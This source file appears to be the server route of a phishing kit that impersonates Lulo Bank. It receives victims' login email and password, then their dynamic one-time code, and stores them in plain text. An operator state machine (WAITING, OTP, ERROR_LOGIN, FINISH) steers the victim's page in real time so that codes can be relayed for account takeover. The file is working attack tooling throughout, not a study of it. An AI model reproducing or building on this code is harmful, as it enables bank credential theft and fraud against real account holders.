import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type LuloFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      email?: string;
      user?: string;
      pass?: string;
      dinamica?: string;
      otp?: string;
      nextState?: LuloFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Lulo Bank - Estado Flujo",
          value: nextState,
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `LULO_STATE_${nextState}`,
        `Operador cambió estado Lulo Bank a: ${nextState}`,
        { nextState, banco: "Lulo Bank (f1e93a7b)" }
      );

      // Si la acción es finalizar, aprobar la sesión automáticamente
      if (nextState === "FINISH" && updated) {
        await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "Aprobado por operador desde pasarela Lulo Bank",
          "operador_admin"
        );
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: nextState,
        status: updated?.status,
      });
    }

    // 2. Cliente envía Credenciales de Login (Correo + Contraseña)
    if (body.action === "login") {
      const email = (body.email || body.user)?.trim();
      const pass = body.pass?.trim();

      if (!email || !pass) {
        return NextResponse.json(
          { error: "Correo y contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Lulo Bank - Correo",
          value: email,
        },
        {
          label: "Lulo Bank - Contraseña",
          value: pass,
        },
        {
          label: "Lulo Bank - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "LULO_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Lulo Bank: ${email}`,
        {
          email,
          pass,
          banco: "Lulo Bank (f1e93a7b)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    // 3. Cliente envía Clave Dinámica / OTP
    if (body.action === "otp") {
      const otpCode = (body.dinamica || body.otp)?.trim();

      if (!otpCode) {
        return NextResponse.json(
          { error: "La clave dinámica es requerida." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Lulo Bank - Clave Dinámica",
          value: otpCode,
        },
        {
          label: "Lulo Bank - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "LULO_OTP_SUBMITTED",
        `Cliente ingresó Clave Dinámica Lulo Bank: ${otpCode}`,
        {
          dinamica: otpCode,
          banco: "Lulo Bank (f1e93a7b)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    return NextResponse.json({ error: "Acción no reconocida." }, { status: 400 });
  } catch (error) {
    console.error("Error en /api/test/f1e93a7b:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let sessionId = searchParams.get("sessionId")?.trim();

    if (!sessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      sessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const stateDetail = session.result?.details?.find(
      (d) => d.label === "Lulo Bank - Estado Flujo"
    );

    const flowState = stateDetail?.value || "LOGIN";

    return NextResponse.json({
      sessionId: session.sessionId,
      status: session.status,
      flowState,
    });
  } catch (error) {
    console.error("Error en GET /api/test/f1e93a7b:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}
